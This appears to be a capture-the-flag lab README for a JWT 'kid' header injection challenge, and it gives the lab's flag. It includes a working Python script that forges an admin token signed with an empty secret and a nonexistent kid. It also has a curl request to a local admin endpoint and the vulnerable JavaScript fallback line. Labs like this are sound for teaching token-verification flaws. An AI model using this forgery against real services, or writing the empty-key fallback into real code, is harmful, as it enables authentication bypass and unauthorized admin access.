# JWT "kid" Header Injection — Easy

**Category:** 07-api
**Flag:** `FLAG{jwt_kid_easy_ok}`

## Objective

Tokens carry a `kid` (Key ID) header telling the server which signing
key to use — a legitimate, common pattern for key rotation. Pick a
`kid` that doesn't exist.

## Run

```bash
./run.sh   # port 15601
```

## Forging a Token

```python
import json, base64, hmac, hashlib

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def forge(payload, secret, kid):
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    h = b64url(json.dumps(header).encode())
    p = b64url(json.dumps(payload).encode())
    sig = hmac.new(secret.encode(), (h + '.' + p).encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64url(sig)}"

token = forge({"username": "attacker", "role": "admin"}, "", "nonexistent-kid")
print(token)
```

```bash
curl -s http://localhost:15601/api/admin -H "Authorization: Bearer <forged token>"
```

## The Bug

```js
const key = KEYS[header.kid] || '';   // 🚨 undefined key silently becomes ''
```

A `kid` that doesn't match any real key resolves to `undefined` —
and instead of rejecting the token, the verifier falls back to an
empty-string HMAC secret. Signing with an empty secret is something
anyone can do themselves.
